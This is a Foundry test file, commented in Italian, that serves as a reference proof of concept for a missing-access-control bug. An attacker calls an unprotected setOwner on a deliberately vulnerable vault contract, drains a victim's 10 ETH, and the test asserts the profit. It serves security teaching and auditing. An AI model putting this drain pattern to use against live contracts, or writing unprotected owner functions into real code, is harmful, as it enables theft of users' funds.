// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

// PoC di riferimento: access control mancante (UnprotectedVault).
// Esegui: forge test --match-path "examples/poc/AccessControl_PoC.t.sol" -vvv

import "forge-std/Test.sol";
import {UnprotectedVault} from "../vulnerable/UnprotectedVault.sol";

contract AccessControlPoC is Test {
    UnprotectedVault vault;
    address victim = makeAddr("victim");
    address attacker = makeAddr("attacker");

    function setUp() public {
        vault = new UnprotectedVault();
        vm.deal(victim, 10 ether);
        vm.prank(victim);
        vault.deposit{value: 10 ether}();
    }

    function test_exploit() public {
        uint256 before = attacker.balance;

        vm.startPrank(attacker);
        vault.setOwner(attacker);   // ← funzione privilegiata senza access control
        vault.withdrawAll();        // ora l'attaccante è owner e svuota il vault
        vm.stopPrank();

        // INVARIANTE DI PROFITTO
        assertGt(attacker.balance, before, "nessun profitto");
        assertEq(attacker.balance - before, 10 ether, "atteso drenaggio di 10 ETH");
        assertEq(address(vault).balance, 0, "vault non svuotato");
    }
}
